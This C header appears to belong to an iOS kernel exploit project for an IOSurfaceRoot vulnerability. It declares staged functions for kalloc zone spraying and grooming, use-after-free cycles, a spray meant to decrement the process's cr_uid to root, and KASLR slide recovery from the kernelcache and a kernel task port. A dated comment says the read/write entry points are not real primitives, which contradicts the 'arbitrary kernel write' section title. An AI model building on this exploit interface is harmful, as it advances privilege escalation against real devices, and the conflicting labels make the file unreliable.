#pragma once
#include <stdint.h>
#include <mach/mach_types.h>  // mach_port_t — needed for bridging-header Swift/clang visibility

// IOSurfaceRoot connection helper (CVE-2026-112477 research).
//
// CORRECTION (2026-12-06): selectors 17/18 are s_set_surface_notify and
// s_remove_surface_notify. This is NOT a kernel read/write primitive. The
// read64/write64 entry points below cannot dereference an arbitrary address;
// they only exercise the notification register/remove lifecycle. Do not use
// them as KREAD/KWRITE.

// Field layout of the fake registry entry, in qword units.
// Resolve on-device with the E4/E5/E6 probe (vary each qword, watch rc).
typedef struct {
    int retain_off;   // qword that must stay >=1 (refcnt)
    int addr_off;     // qword the kernel derefs as the write target
    int val_off;      // qword the kernel copies as the value
    int read_off;     // qword echoed back on dup read
} isurf_layout_t;

// 0 on success, negative on failure.
int isurf_prim_connect(void);

// Set the fake-entry field layout. Defaults: retain=0 addr=2 val=3 read=3.
void isurf_prim_set_layout(const isurf_layout_t *l);

// Diagnostic notification round-trip. Does NOT read kernel memory at addr.
// Returns 0 today; *ok is set 0 because no echo channel exists.
uint64_t isurf_prim_read64(uint64_t addr, int *ok);

// Notification register/remove cycle. Does NOT write kernel memory at addr.
// Returns 0 when the notification was removed, negative on setup failure.
int isurf_prim_write64(uint64_t addr, uint64_t val);

// Close the held connection and free groom slots.
void isurf_prim_disconnect(void);

// Expose the last calibration shape for diagnostics.
int isurf_prim_shape(void);

// Auto-probe the fake-entry field layout on-device. Sweeps each qword slot,
// resolves read_off (dup echo) and retain_off (dereg decrement), then sets
// the layout. Returns 0 on success; *read_off_out/*retain_off_out receive the
// resolved qword indices, or -1 when unresolvable.
int isurf_prim_resolve_layout(int *read_off_out, int *retain_off_out);

// ---- Stage I: Arbitrary kernel write loop ----

// Set kbase_candidate from Stage L (must be called before Stage I functions).
// When built standalone (ISURF_PRIM_STANDALONE), this sets the internal gKbaseCandidate.
// When built together with entry_isurf_uaf.m, gKbaseCandidate is shared via extern.
void isurf_prim_set_kbase(uint64_t kbase);

// Deprecated name. Performs one notification remove cycle and does not touch
// kbase_candidate. *zone_hit_out is always 0. Returns 0 when the notification
// was removed, -6 on BadArgument/AlreadyRegistered, negative on setup failure.
int isurf_prim_kbase_verify(uint64_t kbase_candidate, int *zone_hit_out);

// Stage I-B: blind decrement spray probe for cr_uid.
// Fires `fires` Stage-H UAF cycles with no specific targeting.
// Between each batch of 100 fires checks getuid() — if it dropped from 501,
// fires the remaining (uid_now) decrements to reach 0.
// Returns 1 if uid changed from initial value (possible cr_uid hit), 0 if unchanged.
// NOTE: Probabilistic only — see analysis comments in isurf_primitive.m for why
// blind spray CANNOT reach cr_uid directly (different kalloc zones).
int isurf_prim_stage_I_credpatch_probe(int fires);

// Stage I-C: zone-page spray + adjacent-entry corruption.
// Fills a full kalloc.24 zone page (170 entries), frees the middle entry,
// grooms the freed slot, then fires DEREG on the neighbor entries.
// If the groom misses by one slot, neighbor DEREG decrements the groomed fake-obj's
// first qword — causing an adjacent-zone-entry corruption.
// This is the bridge from kalloc.24 to larger-object UAF (see Stage II).
// `trial_count`: number of free+groom+dereg cycles to attempt.
// `neighbor_dereg_hits_out`: receives count of DEREG write hits on neighbor entries.
// Returns total write hits across all trials, or -1 on setup error.
int isurf_prim_zone_spray_adjacent(int trial_count, int *neighbor_dereg_hits_out);

// Stage I: execute N decrement cycles with no specific targeting.
// Lower-level than the probe; caller controls count and reads getuid() directly.
// Returns count of write hits (rc==0 cycles).
int isurf_prim_fire_n(int n);

// ---- Stage L: KASLR recovery ----

// Scan the on-disk kernelcache for the "KernelCache slide: 0x%016lx\n" string anchor
// and walk back through the ADRP+LDR pair that loads vm_kernel_slide to find its
// unslid global VA. No primitive or tfp0 needed — purely userland file mapping.
//
// Returns the unslid VA of vm_kernel_slide (e.g. 0xFFFFFFF02XXXXXXX) or 0 on failure.
//
// Usage: call early (pre-primitive). Cache the result. After Stage II gives KREAD,
// dereference (returned_va + slide) to read the live vm_kernel_slide value and
// cross-check kbase.
uint64_t isurf_prim_kaslr_slide_global_va(void);

// Recover vm_kernel_slide from the Liter8 TASK_DYLD_INFO shim.
// Requires kernel_task_port (tfp0). The shim stores vm_kernel_slide in
// info.all_image_info_size. Call after Stage II patches the kernelcache.
//
// Returns slide value, or UINT64_MAX on failure.
uint64_t isurf_prim_kaslr_from_task_dyld_info(mach_port_t kernel_task_port);

// Return the unslid kernel base (TEXT_EXEC vmaddr) by mapping the on-disk
// kernelcache and reading its __TEXT_EXEC (or __TEXT) segment vmaddr.
// Device-agnostic: works for any arm64e device on any iOS 27.x build — the
// value is read from whichever kernelcache is on THIS device at run time.
// No primitive or tfp0 needed. Returns 0 on failure (IM4P-wrapped / not found).
uint64_t isurf_prim_kaslr_kbase_unslid(void);

// Install a secondary log sink for kbase diagnostic output (KBASE_DIAG lines).
// Call before isurf_prim_kaslr_kbase_unslid() / isurf_prim_kaslr_slide_global_va()
// to route diagnostics through the in-app nj_log buffer in addition to os_log.
// Pass NULL to clear the sink. The function is called with a plain C string
// (the formatted message, without a trailing newline).
void isurf_prim_set_logfn(void (*fn)(const char *));
